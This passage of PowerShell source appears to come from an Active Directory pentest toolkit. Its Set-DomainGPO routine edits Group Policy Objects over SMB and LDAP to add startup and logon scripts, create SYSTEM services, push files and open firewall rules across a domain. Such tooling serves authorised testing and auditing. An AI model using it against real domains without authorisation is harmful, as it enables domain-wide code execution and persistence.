                                } else {
                                    # Insert before next section
                                    $scriptsIniContent = $scriptsIniContent.Substring(0, $nextSectionIdx).TrimEnd() + "`r`n" + $newEntry + "`r`n" + $scriptsIniContent.Substring($nextSectionIdx)
                                }
                            } else {
                                $scriptsIniContent += $startupSection
                            }

                            Set-Content -Path $scriptsIniPath -Value $scriptsIniContent -Force -ErrorAction Stop

                            & $logger "[Set-DomainGPO] Created startup script at: $scriptFilePath"

                            return @{
                                Success = $true
                                ScriptPath = $scriptFilePath
                                ScriptsIniPath = $scriptsIniPath
                                ScriptIndex = $nextIndex
                            }
                        }.GetNewClosure()

                        if (-not $smbResult -or -not $smbResult.Success) {
                            throw "Failed to create Startup Script via SMB"
                        }

                        # Update GPO machine extensions in AD (Scripts CSE)
                        # {42B5FAAE-6536-11D2-AE5A-0000F87571E3} = Scripts CSE
                        $machineExtensions = "[{42B5FAAE-6536-11D2-AE5A-0000F87571E3}{40B6664F-4972-11D1-A7CA-0000F87571E3}]"
                        $gpoResult = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('gPCMachineExtensionNames') -SizeLimit 1)[0]
                        $currentExtensions = if ($gpoResult -and $gpoResult.gPCMachineExtensionNames) { $gpoResult.gPCMachineExtensionNames } else { $null }
                        if (-not $currentExtensions -or $currentExtensions -notmatch '42B5FAAE-6536-11D2-AE5A-0000F87571E3') {
                            $newExtensions = if ($currentExtensions) { $currentExtensions + $machineExtensions } else { $machineExtensions }
                            $ModifyRequest = New-Object System.DirectoryServices.Protocols.ModifyRequest
                            $ModifyRequest.DistinguishedName = $GPODN
                            $Modification = New-Object System.DirectoryServices.Protocols.DirectoryAttributeModification
                            $Modification.Name = "gPCMachineExtensionNames"
                            $Modification.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Replace
                            $Modification.Add($newExtensions) | Out-Null
                            $ModifyRequest.Modifications.Add($Modification) | Out-Null
                            $Response = $Script:LdapConnection.SendRequest($ModifyRequest)
                            if ($Response.ResultCode -ne [System.DirectoryServices.Protocols.ResultCode]::Success) {
                                throw "LDAP ModifyRequest failed: $($Response.ResultCode) - $($Response.ErrorMessage)"
                            }
                            Write-Log "[Set-DomainGPO] Updated gPCMachineExtensionNames with Scripts extension"
                        }

                        # Increment GPO version
                        $versionResult = Update-GPOVersion -GPODN $GPODN -GPOName $GPOName -Credential $Credential -IncrementMachine -WriteLocation $writeLoc
                        if (-not $versionResult.Success) {
                            Write-adPEASWarning "[Set-DomainGPO] GPO version increment failed: $($versionResult.Message)"
                        }

                        if ($PassThru) {
                            return [PSCustomObject]@{
                                Operation = "AddStartupScript"
                                GPO = $GPOName
                                GPOGUID = $GPOGUID
                                ScriptName = $scriptFileName
                                ScriptPath = $smbResult.ScriptPath
                                ScriptParameters = $ScriptParameters
                                NewVersion = $versionResult.NewVersion
                                Success = $true
                                Message = "Startup Script added successfully"
                            }
                        } else {
                            Show-Line "Successfully added Startup Script to GPO '$GPOName'" -Class Hint
                            Show-KeyValue "Script Name:" $scriptFileName
                            Show-KeyValue "Script Path:" $smbResult.ScriptPath
                            Show-KeyValue "Parameters:" $ScriptParameters
                            Show-KeyValue "GPO Version:" $versionResult.NewVersion
                        }

                    } catch {
                        throw "Failed to add Startup Script: $_"
                    }
                }

                'AddLogonScript' {
                    Write-Log "[Set-DomainGPO] Adding Logon Script to GPO: $GPOName"

                    try {
                        # Validate parameters
                        if (-not $ScriptPath -and -not $ScriptContent) {
                            throw "Either -ScriptPath or -ScriptContent must be specified"
                        }

                        if ($ScriptContent -and -not $ScriptName) {
                            throw "-ScriptName must be specified when using -ScriptContent"
                        }

                        # Determine script content and name
                        $scriptContentToWrite = $null
                        $scriptFileName = $null

                        if ($ScriptPath) {
                            if (-not (Test-Path $ScriptPath)) {
                                throw "Script file not found: $ScriptPath"
                            }
                            # Default code page in, as Set-Content writes it out: every character of a
                            # script without a byte order mark keeps its bytes (measured).
                            $scriptContentToWrite = Get-Content -Path $ScriptPath -Raw
                            $scriptFileName = if ($ScriptName) { $ScriptName } else { Split-Path $ScriptPath -Leaf }
                        } else {
                            $scriptContentToWrite = $ScriptContent
                            $scriptFileName = $ScriptName
                        }

                        # Extract GPO GUID
                        $GPOGUID = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }
                        if (-not $GPOGUID) {
                            throw "Could not extract GUID from GPO DN: $GPODN"
                        }

                        # Prepare variables for closure
                        $domainName = $Script:LDAPContext.Domain
                        $gpoGuid = $GPOGUID
                        $scriptFileNameVal = $scriptFileName
                        $scriptContentVal = $scriptContentToWrite
                        $scriptParamsVal = $ScriptParameters

                        # Use Invoke-SMBAccess to create script and scripts.ini
                        Assert-GPOWriteLocation -WriteLocation $writeLoc -Quiet:$PassThru
                        $gpoRelativeTail = $writeLoc.RelativeTail
                        $gpoUNCRoot = $writeLoc.UNCRoot
                        $smbResult = Invoke-SMBAccess -UNCPath $gpoUNCRoot -Description "Create GPO Logon Script" -ErrorHandling Stop -ScriptBlock {
                            param($basePath)

                            $gpoBasePath = Join-Path $basePath $gpoRelativeTail
                            $userScriptsPath = Join-Path $gpoBasePath "User\Scripts\Logon"

                            if (-not (Test-Path $gpoBasePath)) {
                                throw "SYSVOL folder not found: $gpoBasePath"
                            }

                            # Create folder structure
                            if (-not (Test-Path $userScriptsPath)) {
                                $null = New-Item -Path $userScriptsPath -ItemType Directory -Force -ErrorAction Stop
                            }

                            # Write script file
                            $scriptFilePath = Join-Path $userScriptsPath $scriptFileNameVal
                            Set-Content -Path $scriptFilePath -Value $scriptContentVal -Force -ErrorAction Stop

                            # Create/update scripts.ini in User\Scripts folder
                            $scriptsIniPath = Join-Path $gpoBasePath "User\Scripts\scripts.ini"

                            # Read existing or create new
                            $scriptsIniContent = ""
                            $nextIndex = 0

                            if (Test-Path $scriptsIniPath) {
                                # Default code page in, as Set-Content writes it out: every entry already
                                # in an ini without a byte order mark keeps its bytes (measured).
                                $scriptsIniContent = Get-Content -Path $scriptsIniPath -Raw
                                # Find highest index ONLY within [Logon] section
                                if ($scriptsIniContent -match '\[Logon\]([^\[]+)') {
                                    $logonContent = $Matches[1]
                                    $indexMatches = [regex]::Matches($logonContent, '(\d+)CmdLine')
                                    foreach ($m in $indexMatches) {
                                        $idx = [int]$m.Groups[1].Value
                                        if ($idx -ge $nextIndex) { $nextIndex = $idx + 1 }
                                    }
                                }
                            }

                            # Append logon script entry
                            $logonSection = @"

[Logon]
${nextIndex}CmdLine=$scriptFileNameVal
${nextIndex}Parameters=$scriptParamsVal
"@

                            if ($scriptsIniContent -match '\[Logon\]') {
                                # Append to existing [Logon] section using string manipulation
                                # (avoids regex replacement issues with $ in filenames/parameters)
                                $newEntry = "${nextIndex}CmdLine=$scriptFileNameVal`r`n${nextIndex}Parameters=$scriptParamsVal`r`n"
                                $logonIdx = $scriptsIniContent.IndexOf('[Logon]')
                                # Find end of [Logon] section (next [ or end of string)
                                $afterLogon = $logonIdx + '[Logon]'.Length
                                $nextSectionIdx = $scriptsIniContent.IndexOf('[', $afterLogon)
                                if ($nextSectionIdx -eq -1) {
                                    # [Logon] is last section - append at end
                                    $scriptsIniContent = $scriptsIniContent.TrimEnd() + "`r`n" + $newEntry
                                } else {
                                    # Insert before next section
                                    $scriptsIniContent = $scriptsIniContent.Substring(0, $nextSectionIdx).TrimEnd() + "`r`n" + $newEntry + "`r`n" + $scriptsIniContent.Substring($nextSectionIdx)
                                }
                            } else {
                                $scriptsIniContent += $logonSection
                            }

                            Set-Content -Path $scriptsIniPath -Value $scriptsIniContent -Force -ErrorAction Stop

                            & $logger "[Set-DomainGPO] Created logon script at: $scriptFilePath"

                            return @{
                                Success = $true
                                ScriptPath = $scriptFilePath
                                ScriptsIniPath = $scriptsIniPath
                                ScriptIndex = $nextIndex
                            }
                        }.GetNewClosure()

                        if (-not $smbResult -or -not $smbResult.Success) {
                            throw "Failed to create Logon Script via SMB"
                        }

                        # Update GPO user extensions in AD (Scripts CSE)
                        # {42B5FAAE-6536-11D2-AE5A-0000F87571E3} = Scripts CSE
                        $userExtensions = "[{42B5FAAE-6536-11D2-AE5A-0000F87571E3}{40B6664F-4972-11D1-A7CA-0000F87571E3}]"
                        $gpoResult = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('gPCUserExtensionNames') -SizeLimit 1)[0]
                        $currentExtensions = if ($gpoResult -and $gpoResult.gPCUserExtensionNames) { $gpoResult.gPCUserExtensionNames } else { $null }
                        if (-not $currentExtensions -or $currentExtensions -notmatch '42B5FAAE-6536-11D2-AE5A-0000F87571E3') {
                            $newExtensions = if ($currentExtensions) { $currentExtensions + $userExtensions } else { $userExtensions }
                            $ModifyRequest = New-Object System.DirectoryServices.Protocols.ModifyRequest
                            $ModifyRequest.DistinguishedName = $GPODN
                            $Modification = New-Object System.DirectoryServices.Protocols.DirectoryAttributeModification
                            $Modification.Name = "gPCUserExtensionNames"
                            $Modification.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Replace
                            $Modification.Add($newExtensions) | Out-Null
                            $ModifyRequest.Modifications.Add($Modification) | Out-Null
                            $Response = $Script:LdapConnection.SendRequest($ModifyRequest)
                            if ($Response.ResultCode -ne [System.DirectoryServices.Protocols.ResultCode]::Success) {
                                throw "LDAP ModifyRequest failed: $($Response.ResultCode) - $($Response.ErrorMessage)"
                            }
                            Write-Log "[Set-DomainGPO] Updated gPCUserExtensionNames with Scripts extension"
                        }

                        # Increment GPO version (User-side)
                        $versionResult = Update-GPOVersion -GPODN $GPODN -GPOName $GPOName -Credential $Credential -IncrementUser -WriteLocation $writeLoc
                        if (-not $versionResult.Success) {
                            Write-adPEASWarning "[Set-DomainGPO] GPO version increment failed: $($versionResult.Message)"
                        }

                        if ($PassThru) {
                            return [PSCustomObject]@{
                                Operation = "AddLogonScript"
                                GPO = $GPOName
                                GPOGUID = $GPOGUID
                                ScriptName = $scriptFileName
                                ScriptPath = $smbResult.ScriptPath
                                ScriptParameters = $ScriptParameters
                                NewVersion = $versionResult.NewVersion
                                Success = $true
                                Message = "Logon Script added successfully"
                            }
                        } else {
                            Show-Line "Successfully added Logon Script to GPO '$GPOName'" -Class Hint
                            Show-KeyValue "Script Name:" $scriptFileName
                            Show-KeyValue "Script Path:" $smbResult.ScriptPath
                            Show-KeyValue "Parameters:" $ScriptParameters
                            Show-KeyValue "GPO Version:" $versionResult.NewVersion
                        }

                    } catch {
                        throw "Failed to add Logon Script: $_"
                    }
                }

                'AddService' {
                    Write-Log "[Set-DomainGPO] Adding Service to GPO: $GPOName"

                    try {
                        # Extract GPO GUID
                        $GPOGUID = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }
                        if (-not $GPOGUID) {
                            throw "Could not extract GUID from GPO DN: $GPODN"
                        }

                        # Determine display name
                        $svcDisplayName = if ($ServiceDisplayName) { $ServiceDisplayName } else { $ServiceName }

                        # Map StartType to GPP values
                        $startupTypeValue = switch ($StartType) {
                            'Automatic'            { "AUTOMATIC" }
                            'AutomaticDelayedStart' { "AUTOMATIC" }  # GPP uses AUTOMATIC for delayed start too
                            'Manual'               { "MANUAL" }
                            'Disabled'             { "DISABLED" }
                            default                { "AUTOMATIC" }
                        }

                        # Map ServiceAccount to GPP account values
                        $accountName = switch ($ServiceAccount) {
                            'LocalSystem'    { "NT AUTHORITY\SYSTEM" }
                            'LocalService'   { "NT AUTHORITY\LocalService" }
                            'NetworkService' { "NT AUTHORITY\NetworkService" }
                            default          { $ServiceAccount }  # Domain account as-is
                        }

                        # Generate unique UID for the service item
                        $itemUID = "{" + [guid]::NewGuid().ToString().ToUpper() + "}"

                        # Current timestamp
                        $timestamp = (Format-adPEASDate (Get-Date) 'yyyy-MM-dd HH:mm:ss')

                        # Prepare variables for closure (XML-escaped to prevent injection)
                        $domainName = $Script:LDAPContext.Domain
                        $gpoGuid = $GPOGUID
                        $svcNameVal = [System.Security.SecurityElement]::Escape($ServiceName)
                        $svcDisplayVal = [System.Security.SecurityElement]::Escape($svcDisplayName)
                        $binaryPathVal = [System.Security.SecurityElement]::Escape($BinaryPath)
                        $startupTypeVal = $startupTypeValue
                        $accountVal = [System.Security.SecurityElement]::Escape($accountName)
                        $itemUIDVal = $itemUID
                        $timestampVal = $timestamp

                        # CLSID for Services GPP extension (7150F9BF = Services CSE)
                        $machineExtensions = "[{00000000-0000-0000-0000-000000000000}{7150F9BF-48AD-4DA4-A49C-29EF4A8369BA}][{AADCED64-746C-4633-A97C-D61349046527}{7150F9BF-48AD-4DA4-A49C-29EF4A8369BA}]"

                        # Use Invoke-SMBAccess to create Services.xml
                        Assert-GPOWriteLocation -WriteLocation $writeLoc -Quiet:$PassThru
                        $gpoRelativeTail = $writeLoc.RelativeTail
                        $gpoUNCRoot = $writeLoc.UNCRoot
                        $smbResult = Invoke-SMBAccess -UNCPath $gpoUNCRoot -Description "Create GPO Service" -ErrorHandling Stop -ScriptBlock {
                            param($basePath)

                            $gpoBasePath = Join-Path $basePath $gpoRelativeTail
                            $preferencesPath = Join-Path $gpoBasePath "Machine\Preferences\Services"

                            if (-not (Test-Path $gpoBasePath)) {
                                throw "SYSVOL folder not found: $gpoBasePath"
                            }

                            # Create folder structure
                            if (-not (Test-Path $preferencesPath)) {
                                $null = New-Item -Path $preferencesPath -ItemType Directory -Force -ErrorAction Stop
                            }

                            $servicesXmlPath = Join-Path $preferencesPath "Services.xml"

                            # Service entry XML fragment (used for both create and append)
                            $serviceEntryXml = @"
    <NTService clsid="{AB6F0B67-341F-4B85-86D6-CF13C8E03C7E}" name="$svcNameVal" image="0" changed="$timestampVal" uid="$itemUIDVal" userContext="0" removePolicy="0">
        <Properties startupType="$startupTypeVal" serviceName="$svcNameVal" serviceType="SERVICE_WIN32_OWN_PROCESS" serviceAction="C" timeout="30" accountName="$accountVal" firstFailure="RUNCMD" secondFailure="RUNCMD" thirdFailure="RUNCMD" resetFailCountDelay="0" restartComputerDelay="60000" program="" args="" workingDir="">
            <Program path="$binaryPathVal" displayName="$svcDisplayVal" description="" />
        </Properties>
    </NTService>
"@

                            # Create or update Services.xml
                            if (Test-Path $servicesXmlPath) {
                                # Append to existing file using XmlDocument for robust parsing
                                $xmlDoc = & $readXml $servicesXmlPath
                                $fragment = $xmlDoc.CreateDocumentFragment()
                                $fragment.InnerXml = $serviceEntryXml
                                $xmlDoc.NTServices.AppendChild($fragment) | Out-Null
                                $xmlDoc.Save($servicesXmlPath)
                            } else {
                                # Create new file
                                $newContent = @"
<?xml version="1.0" encoding="UTF-8"?>
<NTServices clsid="{2CFB484A-4E96-4B5D-A0B6-093D2F91E6AE}">
$serviceEntryXml
</NTServices>
"@
                                Set-Content -Path $servicesXmlPath -Value $newContent -Encoding UTF8 -Force -ErrorAction Stop
                            }

                            & $logger "[Set-DomainGPO] Created service configuration at: $servicesXmlPath"

                            return @{
                                Success = $true
                                ServicesXmlPath = $servicesXmlPath
                            }
                        }.GetNewClosure()

                        if (-not $smbResult -or -not $smbResult.Success) {
                            throw "Failed to create Service via SMB"
                        }

                        # Update GPO machine extensions in AD
                        $gpoResult = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('gPCMachineExtensionNames') -SizeLimit 1)[0]
                        $currentExtensions = if ($gpoResult -and $gpoResult.gPCMachineExtensionNames) { $gpoResult.gPCMachineExtensionNames } else { $null }
                        if (-not $currentExtensions -or $currentExtensions -notmatch '7150F9BF-48AD-4DA4-A49C-29EF4A8369BA') {
                            $newExtensions = if ($currentExtensions) { $currentExtensions + $machineExtensions } else { $machineExtensions }
                            $ModifyRequest = New-Object System.DirectoryServices.Protocols.ModifyRequest
                            $ModifyRequest.DistinguishedName = $GPODN
                            $Modification = New-Object System.DirectoryServices.Protocols.DirectoryAttributeModification
                            $Modification.Name = "gPCMachineExtensionNames"
                            $Modification.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Replace
                            $Modification.Add($newExtensions) | Out-Null
                            $ModifyRequest.Modifications.Add($Modification) | Out-Null
                            $Response = $Script:LdapConnection.SendRequest($ModifyRequest)
                            if ($Response.ResultCode -ne [System.DirectoryServices.Protocols.ResultCode]::Success) {
                                throw "LDAP ModifyRequest failed: $($Response.ResultCode) - $($Response.ErrorMessage)"
                            }
                            Write-Log "[Set-DomainGPO] Updated gPCMachineExtensionNames with Services extension"
                        }

                        # Increment GPO version
                        $versionResult = Update-GPOVersion -GPODN $GPODN -GPOName $GPOName -Credential $Credential -IncrementMachine -WriteLocation $writeLoc
                        if (-not $versionResult.Success) {
                            Write-adPEASWarning "[Set-DomainGPO] GPO version increment failed: $($versionResult.Message)"
                        }

                        if ($PassThru) {
                            return [PSCustomObject]@{
                                Operation = "AddService"
                                GPO = $GPOName
                                GPOGUID = $GPOGUID
                                ServiceName = $ServiceName
                                DisplayName = $svcDisplayName
                                BinaryPath = $BinaryPath
                                StartType = $StartType
                                ServiceAccount = $ServiceAccount
                                NewVersion = $versionResult.NewVersion
                                Success = $true
                                Message = "Service added successfully"
                            }
                        } else {
                            Show-Line "Successfully added Service to GPO '$GPOName'" -Class Hint
                            Show-KeyValue "Service Name:" $ServiceName
                            Show-KeyValue "Display Name:" $svcDisplayName
                            Show-KeyValue "Binary Path:" $BinaryPath
                            Show-KeyValue "Start Type:" $StartType
                            Show-KeyValue "Account:" $ServiceAccount
                            Show-KeyValue "GPO Version:" $versionResult.NewVersion
                        }

                    } catch {
                        throw "Failed to add Service: $_"
                    }
                }

                'DeployFile' {
                    Write-Log "[Set-DomainGPO] Deploying file via GPO: $GPOName"

                    try {
                        # Extract GPO GUID
                        $GPOGUID = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }
                        if (-not $GPOGUID) {
                            throw "Could not extract GUID from GPO DN: $GPODN"
                        }

                        # Map FileAction to GPP action values
                        $actionValue = switch ($FileAction) {
                            'Create'  { "C" }
                            'Replace' { "R" }
                            'Update'  { "U" }
                            'Delete'  { "D" }
                            default   { "C" }
                        }

                        # Generate unique UID for the file item
                        $itemUID = "{" + [guid]::NewGuid().ToString().ToUpper() + "}"

                        # Current timestamp
                        $timestamp = (Format-adPEASDate (Get-Date) 'yyyy-MM-dd HH:mm:ss')

                        # Determine if source is UNC or local
                        $isUNC = $SourceFile -match '^\\\\' -or $SourceFile -match '^//'

                        # Prepare variables for closure (XML-escaped to prevent injection)
                        $domainName = $Script:LDAPContext.Domain
                        $gpoGuid = $GPOGUID
                        $sourceFileVal = $SourceFile  # Not escaped - used for file operations
                        $destPathVal = [System.Security.SecurityElement]::Escape($DestinationPath)
                        $actionVal = $actionValue
                        $itemUIDVal = $itemUID
                        $timestampVal = $timestamp
                        $isUNCVal = $isUNC

                        # CLSID for Files GPP extension
                        $machineExtensions = "[{00000000-0000-0000-0000-000000000000}{3BAE7E51-E3F4-41D0-853D-AEB06EFFDBE1}][{AADCED64-746C-4633-A97C-D61349046527}{3BAE7E51-E3F4-41D0-853D-AEB06EFFDBE1}]"

                        # Use Invoke-SMBAccess to create Files.xml
                        Assert-GPOWriteLocation -WriteLocation $writeLoc -Quiet:$PassThru
                        $gpoRelativeTail = $writeLoc.RelativeTail
                        $gpoUNCRoot = $writeLoc.UNCRoot
                        $gpoClientRoot = $writeLoc.ClientRoot
                        $smbResult = Invoke-SMBAccess -UNCPath $gpoUNCRoot -Description "Create GPO File Deployment" -ErrorHandling Stop -ScriptBlock {
                            param($basePath)

                            $gpoBasePath = Join-Path $basePath $gpoRelativeTail
                            $preferencesPath = Join-Path $gpoBasePath "Machine\Preferences\Files"

                            if (-not (Test-Path $gpoBasePath)) {
                                throw "SYSVOL folder not found: $gpoBasePath"
                            }

                            # Create folder structure
                            if (-not (Test-Path $preferencesPath)) {
                                $null = New-Item -Path $preferencesPath -ItemType Directory -Force -ErrorAction Stop
                            }

                            $filesXmlPath = Join-Path $preferencesPath "Files.xml"

                            # Determine fromPath - if local file, need to read and embed or reference from SYSVOL
                            $fromPath = $sourceFileVal
                            if (-not $isUNCVal -and (Test-Path $sourceFileVal)) {
                                # Copy file to SYSVOL and reference from there
                                $fileName = Split-Path $sourceFileVal -Leaf
                                $sysvolFilePath = Join-Path $preferencesPath $fileName
                                Copy-Item -Path $sourceFileVal -Destination $sysvolFilePath -Force -ErrorAction Stop
                                $fromPath = "$gpoClientRoot\Machine\Preferences\Files\$fileName"
                                & $logger "[Set-DomainGPO] Copied source file to SYSVOL: $sysvolFilePath"
                            }

                            # XML-escape the fromPath for safe embedding
                            $fromPathEscaped = [System.Security.SecurityElement]::Escape($fromPath)
                            # Note: GetFileName on already-escaped path would double-escape, so use original DestinationPath
                            $fileNameEscaped = [System.Security.SecurityElement]::Escape([System.IO.Path]::GetFileName($DestinationPath))

                            # File entry XML fragment (used for both create and append)
                            $fileEntryXml = @"
    <File clsid="{50BE44C8-567A-4ED1-B1D0-9234FE1F38AF}" name="$fileNameEscaped" status="$fileNameEscaped" image="0" changed="$timestampVal" uid="$itemUIDVal" userContext="0" removePolicy="0">
        <Properties action="$actionVal" fromPath="$fromPathEscaped" targetPath="$destPathVal" readOnly="0" archive="1" hidden="0" suppress="0" />
    </File>
"@

                            # Create or update Files.xml
                            if (Test-Path $filesXmlPath) {
                                # Append to existing file using XmlDocument for robust parsing
                                $xmlDoc = & $readXml $filesXmlPath
                                $fragment = $xmlDoc.CreateDocumentFragment()
                                $fragment.InnerXml = $fileEntryXml
                                $xmlDoc.Files.AppendChild($fragment) | Out-Null
                                $xmlDoc.Save($filesXmlPath)
                            } else {
                                # Create new file
                                $newContent = @"
<?xml version="1.0" encoding="UTF-8"?>
<Files clsid="{215B2E53-57CE-475c-80FE-9EEC14635851}">
$fileEntryXml
</Files>
"@
                                Set-Content -Path $filesXmlPath -Value $newContent -Encoding UTF8 -Force -ErrorAction Stop
                            }

                            & $logger "[Set-DomainGPO] Created file deployment at: $filesXmlPath"

                            return @{
                                Success = $true
                                FilesXmlPath = $filesXmlPath
                                FromPath = $fromPath
                            }
                        }.GetNewClosure()

                        if (-not $smbResult -or -not $smbResult.Success) {
                            throw "Failed to deploy file via SMB"
                        }

                        # Update GPO machine extensions in AD
                        $gpoResult = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('gPCMachineExtensionNames') -SizeLimit 1)[0]
                        $currentExtensions = if ($gpoResult -and $gpoResult.gPCMachineExtensionNames) { $gpoResult.gPCMachineExtensionNames } else { $null }
                        if (-not $currentExtensions -or $currentExtensions -notmatch '3BAE7E51-E3F4-41D0-853D-AEB06EFFDBE1') {
                            $newExtensions = if ($currentExtensions) { $currentExtensions + $machineExtensions } else { $machineExtensions }
                            $ModifyRequest = New-Object System.DirectoryServices.Protocols.ModifyRequest
                            $ModifyRequest.DistinguishedName = $GPODN
                            $Modification = New-Object System.DirectoryServices.Protocols.DirectoryAttributeModification
                            $Modification.Name = "gPCMachineExtensionNames"
                            $Modification.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Replace
                            $Modification.Add($newExtensions) | Out-Null
                            $ModifyRequest.Modifications.Add($Modification) | Out-Null
                            $Response = $Script:LdapConnection.SendRequest($ModifyRequest)
                            if ($Response.ResultCode -ne [System.DirectoryServices.Protocols.ResultCode]::Success) {
                                throw "LDAP ModifyRequest failed: $($Response.ResultCode) - $($Response.ErrorMessage)"
                            }
                            Write-Log "[Set-DomainGPO] Updated gPCMachineExtensionNames with Files extension"
                        }

                        # Increment GPO version
                        $versionResult = Update-GPOVersion -GPODN $GPODN -GPOName $GPOName -Credential $Credential -IncrementMachine -WriteLocation $writeLoc
                        if (-not $versionResult.Success) {
                            Write-adPEASWarning "[Set-DomainGPO] GPO version increment failed: $($versionResult.Message)"
                        }

                        if ($PassThru) {
                            return [PSCustomObject]@{
                                Operation = "DeployFile"
                                GPO = $GPOName
                                GPOGUID = $GPOGUID
                                SourceFile = $SourceFile
                                DestinationPath = $DestinationPath
                                FromPath = $smbResult.FromPath
                                Action = $FileAction
                                NewVersion = $versionResult.NewVersion
                                Success = $true
                                Message = "File deployment added successfully"
                            }
                        } else {
                            Show-Line "Successfully added File Deployment to GPO '$GPOName'" -Class Hint
                            Show-KeyValue "Source:" $SourceFile
                            Show-KeyValue "Destination:" $DestinationPath
                            Show-KeyValue "Action:" $FileAction
                            Show-KeyValue "GPO Version:" $versionResult.NewVersion
                        }

                    } catch {
                        throw "Failed to deploy file: $_"
                    }
                }

                'AddFirewallRule' {
                    Write-Log "[Set-DomainGPO] Adding Firewall Rule to GPO: $GPOName"

                    try {
                        # Extract GPO GUID
                        $GPOGUID = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }
                        if (-not $GPOGUID) {
                            throw "Could not extract GUID from GPO DN: $GPODN"
                        }

                        # Map direction to registry value
                        $dirValue = if ($RuleDirection -eq 'Inbound') { "1" } else { "2" }

                        # Map action to registry value
                        $actValue = if ($RuleAction -eq 'Allow') { "2" } else { "0" }

                        # Map protocol to registry value
                        $protValue = switch ($RuleProtocol) {
                            'TCP' { "6" }
                            'UDP' { "17" }
                            'Any' { "256" }
                            default { "6" }
                        }

                        # Generate unique UID for the rule
                        $ruleUID = "{" + [guid]::NewGuid().ToString().ToUpper() + "}"

                        # Current timestamp
                        $timestamp = (Format-adPEASDate (Get-Date) 'yyyy-MM-dd HH:mm:ss')

                        # Prepare variables for closure (XML-escaped to prevent injection)
                        $domainName = $Script:LDAPContext.Domain
                        $gpoGuid = $GPOGUID
                        $ruleNameVal = [System.Security.SecurityElement]::Escape($RuleName)
                        $dirVal = $dirValue
                        $actVal = $actValue
                        $protVal = $protValue
                        $localPortVal = if ($RuleLocalPort) { [System.Security.SecurityElement]::Escape($RuleLocalPort) } else { "" }
                        $remotePortVal = if ($RuleRemotePort) { [System.Security.SecurityElement]::Escape($RuleRemotePort) } else { "" }
                        $remoteAddrVal = if ($RuleRemoteAddress -eq 'Any') { "*" } else { [System.Security.SecurityElement]::Escape($RuleRemoteAddress) }
                        $programVal = if ($RuleProgram) { [System.Security.SecurityElement]::Escape($RuleProgram) } else { "" }
                        $ruleUIDVal = $ruleUID
                        $timestampVal = $timestamp

                        # CSE GUIDs for Group Policy Preferences - Windows Firewall
                        # {00000000-0000-0000-0000-000000000000} - Core GP Engine (ensures processing at computer startup)
                        # {AADCED64-746C-4633-A97C-D61349046527} - GPP Core CSE (Client-Side Extension)
                        # {6A4C88C6-C502-4f74-8F60-2CB23EDC24E2} - GPP Firewall CSE (tool extension)
                        $machineExtensions = "[{00000000-0000-0000-0000-000000000000}{6A4C88C6-C502-4f74-8F60-2CB23EDC24E2}][{AADCED64-746C-4633-A97C-D61349046527}{6A4C88C6-C502-4f74-8F60-2CB23EDC24E2}]"

                        # Use Invoke-SMBAccess to create firewall rule via GPP WindowsFirewall.xml
                        Assert-GPOWriteLocation -WriteLocation $writeLoc -Quiet:$PassThru
                        $gpoRelativeTail = $writeLoc.RelativeTail
                        $gpoUNCRoot = $writeLoc.UNCRoot
                        $smbResult = Invoke-SMBAccess -UNCPath $gpoUNCRoot -Description "Create GPO Firewall Rule" -ErrorHandling Stop -ScriptBlock {
                            param($basePath)

                            $gpoBasePath = Join-Path $basePath $gpoRelativeTail

                            if (-not (Test-Path $gpoBasePath)) {
                                throw "SYSVOL folder not found: $gpoBasePath"
                            }

                            # Use Group Policy Preferences Firewall (WFAS)
                            $preferencesPath = Join-Path $gpoBasePath "Machine\Preferences\WindowsFirewall"

                            # Create folder structure
                            if (-not (Test-Path $preferencesPath)) {
                                $null = New-Item -Path $preferencesPath -ItemType Directory -Force -ErrorAction Stop
                            }

                            $firewallXmlPath = Join-Path $preferencesPath "WindowsFirewall.xml"

                            # Build rule direction for XML element name
                            $ruleDirection = if ($dirVal -eq "1") { "In" } else { "Out" }

                            # Firewall rule entry XML fragment (used for both create and append)
                            $ruleEntryXml = @"
        <$($ruleDirection)boundRule clsid="{4DAB7AA8-C1E7-4716-BA2E-42B29C61AE5B}" name="$ruleNameVal" image="0" changed="$timestampVal" uid="$ruleUIDVal" disabled="0" userContext="0" removePolicy="0">
            <Properties name="$ruleNameVal" desc="" appPath="$programVal" svcName="" protocol="$protVal" lPort="$localPortVal" rPort="$remotePortVal" lAddr="" rAddr="$remoteAddrVal" lAddr2_6="" rAddr2_6="" action="$actVal" dir="$dirVal" active="1" defer="0" edgeTraversal="0" lPortMap="" rPortMap="" />
        </$($ruleDirection)boundRule>
"@

                            # Create or update WindowsFirewall.xml (GPP format)
                            if (Test-Path $firewallXmlPath) {
                                # Append to existing file using XmlDocument for robust parsing
                                $xmlDoc = & $readXml $firewallXmlPath
                                $fragment = $xmlDoc.CreateDocumentFragment()
                                $fragment.InnerXml = $ruleEntryXml
                                $xmlDoc.WindowsFirewall.FirewallRules.AppendChild($fragment) | Out-Null
                                $xmlDoc.Save($firewallXmlPath)
                            } else {
                                # Create new file
                                $newContent = @"
<?xml version="1.0" encoding="UTF-8"?>
<WindowsFirewall clsid="{57C84C13-D12F-4B3D-94CB-B5926F861A32}">
    <FirewallRules clsid="{E184E6BA-D8A7-4874-A7CE-1D5ED1226A2A}">
$ruleEntryXml
    </FirewallRules>
</WindowsFirewall>
"@
                                Set-Content -Path $firewallXmlPath -Value $newContent -Encoding UTF8 -Force -ErrorAction Stop
                            }

                            & $logger "[Set-DomainGPO] Created firewall rule at: $firewallXmlPath"

                            return @{
                                Success = $true
                                FirewallXmlPath = $firewallXmlPath
                            }
                        }.GetNewClosure()

                        if (-not $smbResult -or -not $smbResult.Success) {
                            throw "Failed to create Firewall Rule via SMB"
                        }

